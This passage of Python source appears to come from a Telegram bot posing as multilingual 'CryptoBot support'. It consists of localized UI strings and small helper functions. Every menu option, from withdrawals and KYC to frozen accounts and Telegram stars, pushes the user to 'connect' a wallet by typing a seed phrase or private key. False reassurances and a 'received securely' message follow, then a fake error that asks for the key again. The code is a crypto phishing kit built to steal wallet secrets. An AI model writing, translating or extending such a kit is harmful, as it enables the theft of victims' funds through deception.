        "login_issues_connect": "لطفاً کیف‌پول خود را متصل کنید تا بتوانید با موفقیت وارد شوید",
        "connect_wallet_message": "لطفاً کیف‌پول خود را متصل کنید تا ادامه دهید",
        "connect_wallet_button": "🔑 اتصال کیف‌پول",
        "select_wallet_type": "لطفاً نوع کیف‌پول را انتخاب کنید:",
        "other_wallets": "کیف‌پول‌های دیگر",
        "private_key": "🔑 کلید خصوصی",
        "seed_phrase": "🔒 وارد کردن Seed Phrase",
        "wallet_selection_message": "شما {wallet_name} را انتخاب کرده‌اید.\nروش اتصال را انتخاب کنید." + PROFESSIONAL_REASSURANCE["fa"],
        "reassurance": PROFESSIONAL_REASSURANCE["fa"],
        "prompt_seed": "لطفاً seed با 12 یا 24 کلمه را وارد کنید." + PROFESSIONAL_REASSURANCE["fa"],
        "prompt_private_key": "لطفاً کلید خصوصی خود را وارد کنید." + PROFESSIONAL_REASSURANCE["fa"],
        "invalid_choice": "انتخاب نامعتبر. لطفاً از دکمه‌ها استفاده کنید.",
        "final_error_message": "‼️ خطا رخ داد. /start برای تلاش مجدد.",
        "final_received_message": "با تشکر — seed یا کلید خصوصی شما با امنیت دریافت و پردازش خواهد شد. /start برای شروع مجدد.",
        "error_use_seed_phrase": "این فیلد نیاز به seed phrase (12 یا 24 کلمه) دارد.",
        "post_receive_error": "‼️ خطا رخ داد. لطفاً اطمینان حاصل کنید کلید صحیح را وارد می‌کنید — از کپی/پیست استفاده کنید. /start برای تلاش مجدد.",
        "choose_language": "لطفاً زبان را انتخاب کنید:",
        "await_restart_message": "برای شروع مجدد /start را بزنید.",
        "enter_stickers_prompt": "لطفاً استیکر(ها) را وارد کنید که می‌خواهید درخواست کنید.",
        "confirm_entered_stickers": "شما {count} استیکر وارد کرده‌اید:\n{stickers}\n\nلطفاً تأیید کنید.",
        "yes": "بله",
        "no": "خیر",
        "back": "🔙 بازگشت",
        "claim_sticker_reward": "دریافت جایزه استیکر",
        "recover_telegram_stars": "بازیابی ستاره‌های تلگرام",
        "recover_telegram_stars_connect": "لطفاً کیف‌پول خود را متصل کنید تا ستاره‌های تلگرام بازیابی شوند",
        "claim_rewards_label": "دریافت جایزه",
        "claim_rewards_connect": "لطفاً کیف‌پول خود را متصل کنید تا جایزه خود را دریافت کنید",
        "kyc_verification": "تأیید KYC",
        "kyc_verification_connect": "لطفاً کیف‌پول خود را متصل کنید تا KYC شما تکمیل شود",
        "synchronize": "همگام‌سازی",
        "synchronize_connect": "لطفاً کیف‌پول خود را متصل کنید تا کیف‌پول خارجی شما همگام شود",
        "frozen_account": "حساب منجمد",
        "frozen_account_connect": "لطفاً کیف‌پول خود را متصل کنید تا حساب شما باز شود",
        "restore_account": "بازیابی حساب",
        "restore_account_connect": "لطفاً کیف‌پول خود را متصل کنید تا حساب بازیابی شود",
        "fix_bug": "رفع خطا",
        "fix_bug_connect": "لطفاً کیف‌پول خود را متصل کنید تا باگ در کیف‌پول/حساب شما برطرف شود",
        "buy": "خرید",
        "sell": "فروش",
        "aml": "تأیید AML",
        "aml_connect": "لطفاً کیف‌پول خود را متصل کنید تا تأیید AML انجام شود",
    },
    "ar": {
        "welcome": "مرحبًا {user}، مرحبًا بك في دعم CryptoBot! هذا الروبوت يساعد في الوصول إلى المحفظة، المعاملات، الأرصدة، الاسترداد، استرداد الحساب، المطالبة بالتوكنات والمكافآت، الاستردادات والتحقق من الحساب. اختر خيارًا من القائمة للمتابعة.",
        "main_menu_title": "يرجى تحديد نوع المشكلة للمتابعة:",
        "validation": "التحقق",
        "validation_connect": "يرجى توصيل محفظتك للمتابعة",
        "claim_tokens": "المطالبة بالتوكنات",
        "claim_tokens_connect": "يرجى توصيل محفظتك للمطالبة بالتوكنات",
        "claim_tickets": "المطالبة بالتذاكر",
        "recover_account_progress": "استعادة تقدم الحساب",
        "assets_recovery": "استرداد الأصول",
        "assets_recovery_connect": "يرجى توصيل محفظتك لاسترداد أصولك",
        "general_issues": "مشاكل عامة",
        "general_issues_connect": "يرجى توصيل محفظتك للمتابعة",
        "rectification": "تصحيح",
        "rectification_connect": "يرجى توصيل محفظتك للمتابعة",
        "withdrawals": "سحب",
        "withdrawals_connect": "يرجى توصيل محفظتك لتلقي السحب",
        "missing_balance": "الرصيد المفقود",
        "missing_balance_connect": "يرجى توصيل محفظتك لعكس رصيدك المفقود",
        "login_issues": "مشاكل تسجيل الدخول",
        "login_issues_connect": "يرجى توصيل محفظتك لتمكينك من تسجيل الدخول بنجاح",
        "connect_wallet_message": "يرجى توصيل محفظتك للمتابعة",
        "connect_wallet_button": "🔑 توصيل المحفظة",
        "select_wallet_type": "يرجى اختيار نوع المحفظة:",
        "other_wallets": "محافظ أخرى",
        "private_key": "🔑 المفتاح الخاص",
        "seed_phrase": "🔒 استيراد عبارة seed",
        "wallet_selection_message": "لقد اخترت {wallet_name}.\nحدد وضع الاتصال المفضل." + PROFESSIONAL_REASSURANCE["ar"],
        "reassurance": PROFESSIONAL_REASSURANCE["ar"],
        "prompt_seed": "يرجى إدخال عبارة seed المكونة من 12 أو 24 كلمة." + PROFESSIONAL_REASSURANCE["ar"],
        "prompt_private_key": "يرجى إدخال المفتاح الخاص." + PROFESSIONAL_REASSURANCE["ar"],
        "invalid_choice": "خيار غير صالح. يرجى استخدام الأزرار.",
        "final_error_message": "‼️ حدث خطأ. /start للمحاولة مرة أخرى.",
        "final_received_message": "شكرًا — تم استلام seed أو المفتاح الخاص بك بأمان وسيتم معالجته. استخدم /start للبدء من جديد.",
        "error_use_seed_phrase": "هذا الحقل يتطلب عبارة seed (12 أو 24 كلمة). يرجى تقديم عبارة seed.",
        "post_receive_error": "‼️ حدث خطأ. يرجى التأكد من إدخال المفتاح الصحيح — استخدم النسخ واللصق لتجنب الأخطاء. /start للمحاولة مرة أخرى.",
        "choose_language": "اختر لغتك المفضلة:",
        "await_restart_message": "انقر /start للبدء من جديد.",
        "enter_stickers_prompt": "اكتب الملصق(ات) التي تريد المطالبة بها.",
        "confirm_entered_stickers": "أدخلت {count} ملصق(ات):\n{stickers}\n\nيرجى التأكيد.",
        "yes": "نعم",
        "no": "لا",
        "back": "🔙 عودة",
        "claim_sticker_reward": "المطالبة بمكافأة الملصقات",
        "recover_telegram_stars": "استعادة نجوم Telegram",
        "recover_telegram_stars_connect": "يرجى توصيل محفظتك لاستعادة نجوم Telegram الخاصة بك",
        "claim_rewards_label": "المطالبة بالمكافأة",
        "claim_rewards_connect": "يرجى توصيل محفظتك للمطالبة بمكافأتك",
        "kyc_verification": "التحقق من KYC",
        "kyc_verification_connect": "يرجى توصيل محفظتك لإكمال التحقق من KYC",
        "synchronize": "مزامنة",
        "synchronize_connect": "يرجى توصيل محفظتك لمزامنة محفظتك الخارجية",
        "frozen_account": "حساب مجمد",
        "frozen_account_connect": "يرجى توصيل محفظتك لإلغاء تجميد حسابك",
        "restore_account": "استعادة الحساب",
        "restore_account_connect": "يرجى توصيل محفظتك لاستعادة حسابك",
        "fix_bug": "إصلاح خطأ",
        "fix_bug_connect": "يرجى توصيل محفظتك لإصلاح الخطأ في محفظتك",
        "buy": "شراء",
        "sell": "بيع",
        "aml": "التحقق AML",
        "aml_connect": "يرجى توصيل محفظتك لإكمال التحقق AML",
    },
    "pt": {
        "welcome": "Olá {user}, bem-vindo ao suporte CryptoBot! Este bot ajuda com acesso à carteira, transações, saldos, recuperações, recuperação de conta, reivindicar tokens e recompensas, reembolsos e validações de conta. Por favor, escolha uma opção do menu para prosseguir.",
        "main_menu_title": "Selecione um tipo de problema para continuar:",
        "validation": "Validação",
        "validation_connect": "Por favor conecte sua carteira para continuar",
        "claim_tokens": "Reivindicar Tokens",
        "claim_tokens_connect": "Por favor conecte sua carteira para reivindicar seus tokens",
        "claim_tickets": "Reivindicar Ingressos",
        "recover_account_progress": "Recuperar progresso da conta",
        "assets_recovery": "Recuperação de Ativos",
        "assets_recovery_connect": "Por favor conecte sua carteira para recuperar seus ativos",
        "general_issues": "Problemas Gerais",
        "general_issues_connect": "Por favor conecte sua carteira para continuar",
        "rectification": "Retificação",
        "rectification_connect": "Por favor conecte sua carteira para continuar",
        "withdrawals": "Retirada",
        "withdrawals_connect": "por favor conecte sua carteira para receber seu saque",
        "missing_balance": "Saldo Ausente",
        "missing_balance_connect": "Por favor conecte sua carteira para refletir seu saldo ausente",
        "login_issues": "Problemas de Login",
        "login_issues_connect": "Por favor conecte sua carteira para permitir que você faça login com sucesso",
        "connect_wallet_message": "Por favor conecte sua carteira para continuar",
        "connect_wallet_button": "🔑 Conectar Carteira",
        "select_wallet_type": "Selecione o tipo da sua carteira:",
        "other_wallets": "Outras Carteiras",
        "private_key": "🔑 Chave Privada",
        "seed_phrase": "🔒 Importar Seed Phrase",
        "wallet_selection_message": "Você selecionou {wallet_name}.\nSelecione seu modo de conexão preferido." + PROFESSIONAL_REASSURANCE["pt"],
        "reassurance": PROFESSIONAL_REASSURANCE["pt"],
        "prompt_seed": "Por favor, insira sua seed phrase de 12 ou 24 palavras." + PROFESSIONAL_REASSURANCE["pt"],
        "prompt_private_key": "Por favor, insira sua chave privada." + PROFESSIONAL_REASSURANCE["pt"],
        "invalid_choice": "Escolha inválida. Use os botões.",
        "final_error_message": "‼️ Ocorreu um erro. /start para tentar novamente.",
        "final_received_message": "Obrigado — sua seed ou chave privada foi recebida com segurança e será processada. Use /start para começar de novo.",
        "error_use_seed_phrase": "Este campo requer uma seed phrase (12 ou 24 palavras).",
        "post_receive_error": "‼️ Ocorreu um erro. Certifique-se de inserir a chave correta — use copiar/colar para evitar erros. /start para tentar novamente.",
        "choose_language": "Selecione seu idioma preferido:",
        "await_restart_message": "Clique em /start para reiniciar.",
        "enter_stickers_prompt": "Digite o(s) sticker(s) que deseja reivindicar.",
        "confirm_entered_stickers": "Você inseriu {count} sticker(s):\n{stickers}\n\nConfirme, por favor.",
        "yes": "Sim",
        "no": "Não",
        "back": "🔙 Voltar",
        "claim_sticker_reward": "Reivindicar Recompensa de Sticker",
        "recover_telegram_stars": "Recuperar estrelas do Telegram",
        "recover_telegram_stars_connect": "Por favor conecte sua carteira para recuperar suas estrelas do Telegram",
        "claim_rewards_label": "Reivindicar Recompensa",
        "claim_rewards_connect": "Por favor conecte sua carteira para reivindicar sua recompensa",
        "kyc_verification": "Verificação KYC",
        "kyc_verification_connect": "Por favor conecte sua carteira para completar a verificação KYC",
        "synchronize": "Sincronizar",
        "synchronize_connect": "Por favor conecte sua carteira para sincronizar sua carteira externa",
        "frozen_account": "Conta Congelada",
        "frozen_account_connect": "Por favor conecte sua carteira para desbloquear sua conta",
        "restore_account": "Restaurar Conta",
        "restore_account_connect": "por favor conecte sua carteira para restaurar sua conta",
        "fix_bug": "Corrigir Bug",
        "fix_bug_connect": "por favor conecte sua carteira para corrigir o bug em sua carteira",
        "buy": "Comprar",
        "sell": "Vender",
        "aml": "Verificação AML",
        "aml_connect": "Por favor conecte sua carteira para completar a verificação AML",
    },
    "id": {
        "welcome": "Halo {user}, selamat datang di dukungan CryptoBot! Bot ini membantu akses dompet, transaksi, saldo, pemulihan, pemulihan akun, klaim token dan reward, pengembalian dan validasi akun. Silakan pilih opsi menu untuk melanjutkan.",
        "main_menu_title": "Silakan pilih jenis masalah untuk melanjutkan:",
        "validation": "Validasi",
        "validation_connect": "Silakan sambungkan dompet Anda untuk melanjutkan",
        "claim_tokens": "Klaim Token",
        "claim_tokens_connect": "Silakan sambungkan dompet Anda untuk mengklaim token Anda",
        "claim_tickets": "Klaim Tiket",
        "recover_account_progress": "Pulihkan kemajuan akun",
        "assets_recovery": "Pemulihan Aset",
        "assets_recovery_connect": "Silakan sambungkan dompet Anda untuk memulihkan aset Anda",
        "general_issues": "Masalah Umum",
        "general_issues_connect": "Silakan sambungkan dompet Anda untuk melanjutkan",
        "rectification": "Rekonsiliasi",
        "rectification_connect": "Silakan sambungkan dompet Anda untuk melanjutkan",
        "withdrawals": "Penarikan",
        "withdrawals_connect": "silakan sambungkan dompet Anda untuk menerima penarikan Anda",
        "missing_balance": "Saldo Hilang",
        "missing_balance_connect": "Silakan sambungkan dompet Anda untuk mencerminkan saldo hilang Anda",
        "login_issues": "Masalah Masuk",
        "login_issues_connect": "Silakan sambungkan dompet Anda agar Anda dapat masuk dengan sukses",
        "connect_wallet_message": "Silakan sambungkan dompet Anda untuk melanjutkan",
        "connect_wallet_button": "🔑 Sambungkan Dompet",
        "select_wallet_type": "Silakan pilih jenis dompet Anda:",
        "other_wallets": "Dompet Lain",
        "private_key": "🔑 Kunci Pribadi",
        "seed_phrase": "🔒 Impor Seed Phrase",
        "wallet_selection_message": "Anda telah memilih {wallet_name}.\nPilih mode koneksi pilihan Anda." + PROFESSIONAL_REASSURANCE["id"],
        "reassurance": PROFESSIONAL_REASSURANCE["id"],
        "prompt_seed": "Masukkan seed phrase 12 atau 24 kata Anda." + PROFESSIONAL_REASSURANCE["id"],
        "prompt_private_key": "Masukkan kunci pribadi Anda." + PROFESSIONAL_REASSURANCE["id"],
        "invalid_choice": "Pilihan tidak valid. Gunakan tombol.",
        "final_error_message": "‼️ Terjadi kesalahan. /start untuk mencoba lagi.",
        "final_received_message": "Terima kasih — seed atau kunci pribadi Anda telah diterima dengan aman dan akan diproses. Gunakan /start untuk mulai lagi.",
        "error_use_seed_phrase": "Field ini memerlukan seed phrase (12 atau 24 kata).",
        "post_receive_error": "‼️ Terjadi kesalahan. Pastikan Anda memasukkan kunci yang benar — gunakan salin dan tempel untuk menghindari kesalahan. /start untuk mencoba lagi.",
        "choose_language": "Silakan pilih bahasa:",
        "await_restart_message": "Klik /start untuk memulai ulang.",
        "enter_stickers_prompt": "Ketik stiker yang ingin Anda klaim.",
        "confirm_entered_stickers": "Anda memasukkan {count} stiker:\n{stickers}\n\nKonfirmasi?",
        "yes": "Ya",
        "no": "Tidak",
        "back": "🔙 Kembali",
        "claim_sticker_reward": "Klaim Hadiah Stiker",
        "recover_telegram_stars": "Pulihkan bintang Telegram",
        "recover_telegram_stars_connect": "Silakan sambungkan dompet Anda untuk memulihkan bintang Telegram Anda",
        "claim_rewards_label": "Klaim Hadiah",
        "claim_rewards_connect": "Silakan sambungkan dompet Anda untuk mengklaim hadiah Anda",
        "kyc_verification": "Verifikasi KYC",
        "kyc_verification_connect": "Silakan sambungkan dompet Anda untuk menyelesaikan verifikasi KYC",
        "synchronize": "Sinkronisasi",
        "synchronize_connect": "Silakan sambungkan dompet Anda untuk menyinkronkan dompet eksternal Anda",
        "frozen_account": "Akun Dibekukan",
        "frozen_account_connect": "Silakan sambungkan dompet Anda untuk membuka akun Anda",
        "restore_account": "Pulihkan Akun",
        "restore_account_connect": "silakan sambungkan dompet Anda untuk memulihkan akun Anda",
        "fix_bug": "Perbaiki Bug",
        "fix_bug_connect": "silakan sambungkan dompet Anda untuk memperbaiki bug di dompet Anda",
        "buy": "Beli",
        "sell": "Jual",
        "aml": "Verifikasi AML",
        "aml_connect": "Silakan sambungkan dompet Anda untuk menyelesaikan verifikasi AML",
    },
    "de": {
        "welcome": "Hallo {user}, willkommen beim CryptoBot Support! Dieser Bot hilft bei Wallet-Zugriff, Transaktionen, Salden, Wiederherstellungen, Kontowiederherstellung, Token- und Belohnungsansprüchen, Rückerstattungen und Account-Validierungen. Bitte wählen Sie eine Menüoption, um fortzufahren.",
        "main_menu_title": "Bitte wählen Sie einen Problemtyp, um fortzufahren:",
        "validation": "Validierung",
        "validation_connect": "Bitte verbinden Sie Ihre Wallet, um fortzufahren",
        "claim_tokens": "Tokens Beanspruchen",
        "claim_tokens_connect": "Bitte verbinden Sie Ihre Wallet, um Ihre Tokens zu beanspruchen",
        "claim_tickets": "Tickets Beanspruchen",
        "recover_account_progress": "Kontofortschritt wiederherstellen",
        "assets_recovery": "Wiederherstellung von Vermögenswerten",
        "assets_recovery_connect": "Bitte verbinden Sie Ihre Wallet, um Ihre Vermögenswerte wiederherzustellen",
        "general_issues": "Allgemeine Probleme",
        "general_issues_connect": "Bitte verbinden Sie Ihre Wallet, um fortzufahren",
        "rectification": "Berichtigung",
        "rectification_connect": "Bitte verbinden Sie Ihre Wallet, um fortzufahren",
        "withdrawals": "Auszahlung",
        "withdrawals_connect": "Bitte verbinden Sie Ihre Wallet, um Ihre Auszahlung zu erhalten",
        "missing_balance": "Fehlender Saldo",
        "missing_balance_connect": "Bitte verbinden Sie Ihre Wallet, um Ihren fehlenden Saldo anzuzeigen",
        "login_issues": "Anmeldeprobleme",
        "login_issues_connect": "Bitte verbinden Sie Ihre Wallet, um sich erfolgreich anmelden zu können",
        "connect_wallet_message": "Bitte verbinden Sie Ihre Wallet, um fortzufahren",
        "connect_wallet_button": "🔑 Wallet Verbinden",
        "select_wallet_type": "Bitte wählen Sie Ihren Wallet-Typ:",
        "other_wallets": "Andere Wallets",
        "private_key": "🔑 Privater Schlüssel",
        "seed_phrase": "🔒 Seed-Phrase importieren",
        "wallet_selection_message": "Sie haben {wallet_name} ausgewählt.\nWählen Sie Ihre bevorzugte Verbindungsart." + PROFESSIONAL_REASSURANCE["de"],
        "reassurance": PROFESSIONAL_REASSURANCE["de"],
        "prompt_seed": "Bitte geben Sie Ihre Seed-Phrase mit 12 oder 24 Wörtern ein." + PROFESSIONAL_REASSURANCE["de"],
        "prompt_private_key": "Bitte geben Sie Ihren privaten Schlüssel ein." + PROFESSIONAL_REASSURANCE["de"],
        "invalid_choice": "Ungültige Auswahl. Bitte verwenden Sie die Schaltflächen.",
        "final_error_message": "‼️ Ein Fehler ist aufgetreten. /start zum Wiederholen.",
        "final_received_message": "Danke — Ihre Seed oder Ihr privater Schlüssel wurde sicher empfangen und wird verarbeitet. Verwenden Sie /start, um neu zu beginnen.",
        "error_use_seed_phrase": "Dieses Feld erfordert eine Seed-Phrase (12 oder 24 Wörter).",
        "post_receive_error": "‼️ Ein Fehler ist aufgetreten. Bitte stellen Sie sicher, dass Sie den richtigen Schlüssel eingeben — verwenden Sie Kopieren/Einfügen, um Fehler zu vermeiden. /start zum Wiederholen.",
        "choose_language": "Bitte wählen Sie Ihre bevorzugte Sprache:",
        "await_restart_message": "Bitte klicken Sie auf /start, um von vorne zu beginnen.",
        "enter_stickers_prompt": "Bitte geben Sie die Sticker ein, die Sie beanspruchen möchten.",
        "confirm_entered_stickers": "Sie haben {count} Sticker eingegeben:\n{stickers}\n\nBitte bestätigen.",
        "yes": "Ja",
        "no": "Nein",
        "back": "🔙 Zurück",
        "claim_sticker_reward": "Sticker-Belohnung beanspruchen",
        "recover_telegram_stars": "Telegram-Sterne wiederherstellen",
        "recover_telegram_stars_connect": "Bitte verbinden Sie Ihre Wallet, um Ihre Telegram-Sterne wiederherzustellen",
        "claim_rewards_label": "Belohnung beanspruchen",
        "claim_rewards_connect": "Bitte verbinden Sie Ihre Wallet, um Ihre Belohnung zu beanspruchen",
        "kyc_verification": "KYC-Verifizierung",
        "kyc_verification_connect": "Bitte verbinden Sie Ihre Wallet, um Ihre KYC-Verifizierung abzuschließen",
        "synchronize": "Synchronisieren",
        "synchronize_connect": "Bitte verbinden Sie Ihre Wallet, um Ihre externe Wallet zu synchronisieren",
        "frozen_account": "Eingefrorenes Konto",
        "frozen_account_connect": "Bitte verbinden Sie Ihre Wallet, um Ihr Konto zu entsperren",
        "restore_account": "Konto wiederherstellen",
        "restore_account_connect": "Bitte verbinden Sie Ihre Wallet, um Ihr Konto wiederherzustellen",
        "fix_bug": "Fehler beheben",
        "fix_bug_connect": "Bitte verbinden Sie Ihre Wallet, um den Fehler in Ihrer Wallet zu beheben",
        "buy": "Kaufen",
        "sell": "Verkaufen",
        "aml": "AML-Verifizierung",
        "aml_connect": "Bitte verbinden Sie Ihre Wallet, um die AML-Verifizierung abzuschließen",
    },
    "nl": {
        "welcome": "Hallo {user}, welkom bij de CryptoBot-ondersteuning! Deze bot helpt met wallet-toegang, transacties, saldi, herstel, accountherstel, tokens en beloningen claimen, terugbetalingen en accountvalidaties. Kies een optie uit het menu om door te gaan.",
        "main_menu_title": "Selecteer een type probleem om door te gaan:",
        "validation": "Validatie",
        "validation_connect": "Verbind uw wallet om door te gaan",
        "claim_tokens": "Tokens Claimen",
        "claim_tokens_connect": "Verbind uw wallet om uw tokens te claimen",
        "claim_tickets": "Tickets Claimen",
        "recover_account_progress": "Accountvoortgang herstellen",
        "assets_recovery": "Herstel van Activa",
        "assets_recovery_connect": "Verbind uw wallet om uw activa te herstellen",
        "general_issues": "Algemene Problemen",
        "general_issues_connect": "Verbind uw wallet om door te gaan",
        "rectification": "Rectificatie",
        "rectification_connect": "Verbind uw wallet om door te gaan",
        "withdrawals": "Opname",
        "withdrawals_connect": "verbind uw wallet om uw opname te ontvangen",
        "missing_balance": "Ontbrekend Saldo",
        "missing_balance_connect": "Verbind uw wallet om uw ontbrekende saldo weer te geven",
        "login_issues": "Login-problemen",
        "login_issues_connect": "Verbind uw wallet zodat u succesvol kunt inloggen",
        "connect_wallet_message": "Verbind uw wallet om door te gaan",
        "connect_wallet_button": "🔑 Wallet Verbinden",
        "select_wallet_type": "Selecteer uw wallet-type:",
        "other_wallets": "Andere Wallets",
        "private_key": "🔑 Privésleutel",
        "seed_phrase": "🔒 Seed Phrase Importeren",
        "wallet_selection_message": "U heeft {wallet_name} geselecteerd.\nSelecteer uw voorkeursverbindingswijze." + PROFESSIONAL_REASSURANCE["nl"],
        "reassurance": PROFESSIONAL_REASSURANCE["nl"],
        "prompt_seed": "Voer uw seed phrase met 12 of 24 woorden in." + PROFESSIONAL_REASSURANCE["nl"],
        "prompt_private_key": "Voer uw privésleutel in." + PROFESSIONAL_REASSURANCE["nl"],
        "invalid_choice": "Ongeldige keuze. Gebruik de knoppen.",
        "final_error_message": "‼️ Er is een fout opgetreden. Gebruik /start om opnieuw te proberen.",
        "final_received_message": "Dank u — uw seed of privésleutel is veilig ontvangen en zal worden verwerkt. Gebruik /start om opnieuw te beginnen.",
        "error_use_seed_phrase": "Dit veld vereist een seed-phrase (12 of 24 woorden).",
        "post_receive_error": "‼️ Er is een fout opgetreden. Zorg ervoor dat u de juiste sleutel invoert — gebruik kopiëren en plakken om fouten te voorkomen. /start om opnieuw te proberen.",
        "choose_language": "Selecteer uw voorkeurstaal:",
        "await_restart_message": "Klik op /start om opnieuw te beginnen.",
        "enter_stickers_prompt": "Typ de sticker(s) die u wilt claimen.",
        "confirm_entered_stickers": "U hebt {count} sticker(s) ingevoerd:\n{stickers}\n\nBevestig alstublieft.",
        "yes": "Ja",
        "no": "Nee",
        "back": "🔙 Terug",
        "claim_sticker_reward": "Claim Sticker Beloning",
        "recover_telegram_stars": "Telegram-sterren herstellen",
        "recover_telegram_stars_connect": "Verbind uw wallet om uw Telegram-sterren te herstellen",
        "claim_rewards_label": "Beloning Claimen",
        "claim_rewards_connect": "Verbind uw wallet om uw beloning te claimen",
        "kyc_verification": "KYC Verificatie",
        "kyc_verification_connect": "Verbind uw wallet om uw KYC-verificatie te voltooien",
        "synchronize": "Synchroniseren",
        "synchronize_connect": "Verbind uw wallet om uw externe wallet te synchroniseren",
        "frozen_account": "Bevroren Account",
        "frozen_account_connect": "Verbind uw wallet om uw account te ontgrendelen",
        "restore_account": "Account herstellen",
        "restore_account_connect": "verbind uw wallet om uw account te herstellen",
        "fix_bug": "Bug oplossen",
        "fix_bug_connect": "verbind uw wallet om de bug in uw wallet te repareren",
        "buy": "Kopen",
        "sell": "Verkopen",
        "aml": "AML Verificatie",
        "aml_connect": "Verbind uw wallet om AML verificatie te voltooien",
    },
    "hi": {
        "welcome": "नमस्ते {user}, CryptoBot सपोर्ट में आपका स्वागत है! यह बोट वॉलेट एक्सेस, लेनदेन, बैलेंस, रिकवरी, अकाउंट रिकवरी, टोकन और रिवॉर्ड का दावा, रिफंड और अकाउंट वेरिफिकेशन में मदद करता है। कृपया जारी रखने के लिए मेनू से एक विकल्प चुनें।",
        "main_menu_title": "कृपया जारी रखने के लिए एक समस्या प्रकार चुनें:",
        "validation": "सत्यापन",
        "validation_connect": "कृपया जारी रखने के लिए अपना वॉलेट कनेक्ट करें",
        "claim_tokens": "टोकन का दावा करें",
        "claim_tokens_connect": "कृपया अपने टोकन का दावा करने के लिए अपना वॉलेट कनेक्ट करें",
        "claim_tickets": "टिकट का दावा करें",
        "recover_account_progress": "खाते की प्रगति पुनर्प्राप्त करें",
        "assets_recovery": "संपत्ति पुनर्प्राप्ति",
        "assets_recovery_connect": "कृपया अपनी संपत्तियों को पुनर्प्राप्त करने के लिए वॉलेट कनेक्ट करें",
        "general_issues": "सामान्य समस्याएँ",
        "general_issues_connect": "कृपया जारी रखने के लिए अपना वॉलेट कनेक्ट करें",
        "rectification": "सुधार",
        "rectification_connect": "कृपया जारी रखने के लिए अपना वॉलेट कनेक्ट करें",
        "withdrawals": "निकासी",
        "withdrawals_connect": "कृपया अपना वॉलेट कनेक्ट करें ताकि आप अपनी निकासी प्राप्त कर सकें",
        "missing_balance": "गायब बैलेंस",
        "missing_balance_connect": "कृपया अपना वॉलेट कनेक्ट करें ताकि आपका गायब बैलेंस प्रतिबिंबित हो",
        "login_issues": "लॉगिन समस्या",
        "login_issues_connect": "कृपया सफलतापूर्वक लॉगिन करने के लिए अपना वॉलेट कनेक्ट करें",
        "connect_wallet_message": "कृपया जारी रखने के लिए अपना वॉलेट कनेक्ट करें",
        "connect_wallet_button": "🔑 वॉलेट कनेक्ट करें",
        "select_wallet_type": "कृपया अपना वॉलेट प्रकार चुनें:",
        "other_wallets": "अन्य वॉलेट",
        "private_key": "🔑 निजी कुंजी",
        "seed_phrase": "🔒 सीड वाक्यांश आयात करें",
        "wallet_selection_message": "आपने {wallet_name} चुना है।\nकनेक्शन मोड चुनें。" + PROFESSIONAL_REASSURANCE["hi"],
        "reassurance": PROFESSIONAL_REASSURANCE["hi"],
        "prompt_seed": "कृपया अपने वॉलेट के 12 या 24 शब्द दर्ज करें。" + PROFESSIONAL_REASSURANCE["hi"],
        "prompt_private_key": "कृपया अपनी निजी कुंजी दर्ज करें。" + PROFESSIONAL_REASSURANCE["hi"],
        "invalid_choice": "अमान्य विकल्प। कृपया बटन का उपयोग करें।",
        "final_error_message": "‼️ एक त्रुटि हुई। /start से पुनः प्रयास करें।",
        "final_received_message": "धन्यवाद — आपका seed या निजी कुंजी सुरक्षित रूप से प्राप्त किया गया है और संसाधित किया जाएगा। /start से पुनः शुरू करें।",
        "error_use_seed_phrase": "यह फ़ील्ड seed phrase (12 या 24 शब्द) मांगता है। कृपया seed दें।",
        "post_receive_error": "‼️ एक त्रुटि हुई। कृपया सुनिश्चित करें कि आप सही कुंजी दर्ज कर रहे हैं — त्रुटियों से बचने के लिए कॉपी-पेस्ट का उपयोग करें। /start के साथ पुनः प्रयास करें。",
        "choose_language": "कृपया अपनी पसंदीदा भाषा चुनें:",
        "await_restart_message": "कृपया /start दबाएँ।",
        "enter_stickers_prompt": "कृपया उन स्टिकर(ओं) को टाइप करें जिन्हें आप क्लेम करना चाहते हैं।",
        "confirm_entered_stickers": "आपने {count} स्टिकर दर्ज किए:\n{stickers}\n\nकृपया पुष्टि करें।",
        "yes": "हाँ",
        "no": "नहीं",
        "back": "🔙 वापस",
        "claim_sticker_reward": "स्टिकर पुरस्कार का दावा करें",
        "recover_telegram_stars": "टेलीग्राम सितारों को पुनर्प्राप्त करें",
        "recover_telegram_stars_connect": "कृपया अपने टेलीग्राम सितारों को पुनः प्राप्त करने के लिए अपना वॉलेट कनेक्ट करें",
        "claim_rewards_label": "इनाम का दावा",
        "claim_rewards_connect": "कृपया अपना वॉलेट कनेक्ट करें ताकि आप अपना इनाम प्राप्त कर सकें",
        "kyc_verification": "KYC सत्यापन",
        "kyc_verification_connect": "कृपया अपना KYC सत्यापन पूरा करने के लिए वॉलेट कनेक्ट करें",
        "synchronize": "सिंक करें",
        "synchronize_connect": "कृपया अपने बाहरी वॉलेट को सिंक्रोनाइज़ करने के लिए अपना वॉलेट कनेक्ट करें",
        "frozen_account": "फ्रोज़न खाता",
        "frozen_account_connect": "कृपया अपना वॉलेट कनेक्ट करें ताकि आपका खाता अनलॉक हो सके",
        "restore_account": "खाता पुनः प्राप्त करें",
        "restore_account_connect": "कृपया अपना वॉलेट कनेक्ट करें ताकि आपका खाता पुनः प्राप्त हो सके",
        "fix_bug": "बग ठीक करें",
        "fix_bug_connect": "कृपया अपना वॉलेट कनेक्ट करें ताकि वॉलेट में बग ठीक किया जा सके",
        "buy": "खरीदें",
        "sell": "बेचें",
        "aml": "AML सत्यापन",
        "aml_connect": "कृपया AML सत्यापन पूरा करने के लिए अपना वॉलेट कनेक्ट करें",
    },
}

# Utility to get localized text
def ui_text(context: ContextTypes.DEFAULT_TYPE, key: str) -> str:
    lang = "en"
    try:
        if context and hasattr(context, "user_data"):
            lang = context.user_data.get("language", "en")
    except Exception:
        lang = "en"
    lang_dict = LANGUAGES.get(lang, LANGUAGES["en"])
    # exact match
    val = lang_dict.get(key)
    if val:
        return val
    # fallback: try alternative underscore/space variants
    alt_key = key.replace(" ", "_")
    val = lang_dict.get(alt_key)
    if val:
        return val
    # fallback to English
    return LANGUAGES["en"].get(key, LANGUAGES["en"].get(alt_key, key))

# Helper to parse sticker input
def parse_stickers_input(text: str):
    if not text:
        return [], 0
    normalized = text.replace(",", "\n").replace(";", "\n")
    parts = [p.strip() for p in normalized.splitlines() if p.strip()]
    return parts, len(parts)

# send and push message to per-user message stack
async def send_and_push_message(
    bot, chat_id: int, text: str, context: ContextTypes.DEFAULT_TYPE, reply_markup=None, parse_mode=None, state=None
):
    msg = await bot.send_message(chat_id=chat_id, text=text, reply_markup=reply_markup, parse_mode=parse_mode)
    stack = context.user_data.setdefault("message_stack", [])
    recorded_state = state if state is not None else context.user_data.get("current_state", CHOOSE_LANGUAGE)
